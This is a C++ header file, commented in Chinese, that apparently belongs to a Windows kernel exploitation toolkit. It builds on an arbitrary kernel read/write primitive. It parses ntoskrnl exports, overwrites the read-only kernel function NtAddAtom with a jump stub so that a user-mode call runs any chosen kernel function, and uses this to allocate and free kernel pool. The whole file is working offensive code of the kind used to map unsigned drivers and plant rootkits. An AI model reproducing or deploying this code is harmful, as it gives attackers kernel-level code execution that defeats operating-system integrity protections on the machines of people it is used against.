// KernelUtils.h - 内核高级能力工具集（符号解析 / 任意内核函数调用 / 池分配）
#pragma once

#include "../common.h"
#include "KernelRw.h"

namespace receipt {

class KernelUtils {
public:
    // 解析内核模块导出函数地址
    static uint64_t GetKernelExport(IKernelRw* rw, uint64_t moduleBase, const char* name) {
        uint8_t dos[0x40] = {0};
        if (!rw->readMemory(moduleBase, dos, 0x40)) return 0;
        if (dos[0] != 'M' || dos[1] != 'Z') return 0;
        uint32_t peOff = *reinterpret_cast<uint32_t*>(&dos[0x3C]);

        uint8_t pe[0x200] = {0};
        if (!rw->readMemory(moduleBase + peOff, pe, 0x200)) return 0;
        uint32_t exportRva = *reinterpret_cast<uint32_t*>(&pe[0x88]);
        uint32_t exportSize = *reinterpret_cast<uint32_t*>(&pe[0x8C]);
        if (exportRva == 0 || exportSize == 0) return 0;

        std::vector<uint8_t> exp(exportSize);
        if (!rw->readMemory(moduleBase + exportRva, exp.data(), exportSize)) return 0;

        uint32_t numNames = *reinterpret_cast<uint32_t*>(&exp[0x18]);
        uint32_t addrNames = *reinterpret_cast<uint32_t*>(&exp[0x20]);
        uint32_t addrOrds = *reinterpret_cast<uint32_t*>(&exp[0x24]);
        uint32_t addrFuncs = *reinterpret_cast<uint32_t*>(&exp[0x1C]);
        size_t nameLen = strlen(name);

        for (uint32_t i = 0; i < numNames; i++) {
            int nameIdx = static_cast<int>(addrNames - exportRva + i * 4);
            if (nameIdx < 0 || nameIdx + 4 > (int)exp.size()) continue;
            uint32_t nameRva = *reinterpret_cast<uint32_t*>(&exp[nameIdx]);
            std::vector<uint8_t> buf(nameLen + 1);
            if (!rw->readMemory(moduleBase + nameRva, buf.data(), buf.size())) continue;
            if (memcmp(buf.data(), name, nameLen) != 0) continue;

            int ordIdx = static_cast<int>(addrOrds - exportRva + i * 2);
            if (ordIdx < 0 || ordIdx + 2 > (int)exp.size()) continue;
            uint16_t ord = *reinterpret_cast<uint16_t*>(&exp[ordIdx]);

            int funcIdx = static_cast<int>(addrFuncs - exportRva + ord * 4);
            if (funcIdx < 0 || funcIdx + 4 > (int)exp.size()) continue;
            uint32_t funcRva = *reinterpret_cast<uint32_t*>(&exp[funcIdx]);
            if (funcRva >= exportRva && funcRva < exportRva + exportSize) continue;  // 前向导出
            return moduleBase + funcRva;
        }
        return 0;
    }

    // 通过 hook ntoskrnl!NtAddAtom 调用任意内核函数（最多 4 参数）
    static bool CallKernelFunction(IKernelRw* rw, uint64_t target, uint64_t& result,
            uint64_t a1 = 0, uint64_t a2 = 0, uint64_t a3 = 0, uint64_t a4 = 0) {
        result = 0;
        HMODULE ntdll = GetModuleHandleA("ntdll.dll");
        if (!ntdll) ntdll = LoadLibraryA("ntdll.dll");
        void* userNtAddAtom = reinterpret_cast<void*>(GetProcAddress(ntdll, "NtAddAtom"));
        if (!userNtAddAtom) return false;

        uint64_t kernelNtAddAtom = GetKernelExport(rw, rw->ntoskrnlBase(), "NtAddAtom");
        if (kernelNtAddAtom == 0) return false;

        // jmp rax: 48 B8 <addr> FF E0
        uint8_t jmp[12] = {0x48, 0xB8};
        memcpy(jmp + 2, &target, 8);
        jmp[10] = 0xFF; jmp[11] = 0xE0;

        uint8_t orig[12] = {0};
        if (!rw->readMemory(kernelNtAddAtom, orig, 12)) return false;
        if (!rw->writeToReadOnlyMemory(kernelNtAddAtom, jmp, 12)) return false;

        using NtAddAtomFn = uint64_t(WINAPI*)(uint64_t, uint64_t, uint64_t, uint64_t);
        auto fn = reinterpret_cast<NtAddAtomFn>(userNtAddAtom);
        result = fn(a1, a2, a3, a4);

        // 恢复
        rw->writeToReadOnlyMemory(kernelNtAddAtom, orig, 12);
        return true;
    }

    // 内核池分配
    static uint64_t AllocatePool(IKernelRw* rw, uint32_t size) {
        uint64_t exAlloc = GetKernelExport(rw, rw->ntoskrnlBase(), "ExAllocatePoolWithTag");
        if (exAlloc == 0) return 0;
        uint64_t pool = 0;
        if (CallKernelFunction(rw, exAlloc, pool, 0 /*NonPagedPool*/, size, 0x74636552 /*'Rect'*/))
            return pool;
        return 0;
    }

    static bool FreePool(IKernelRw* rw, uint64_t addr) {
        uint64_t exFree = GetKernelExport(rw, rw->ntoskrnlBase(), "ExFreePool");
        if (exFree == 0) return false;
        uint64_t dummy = 0;
        return CallKernelFunction(rw, exFree, dummy, addr);
    }
};

} // namespace receipt
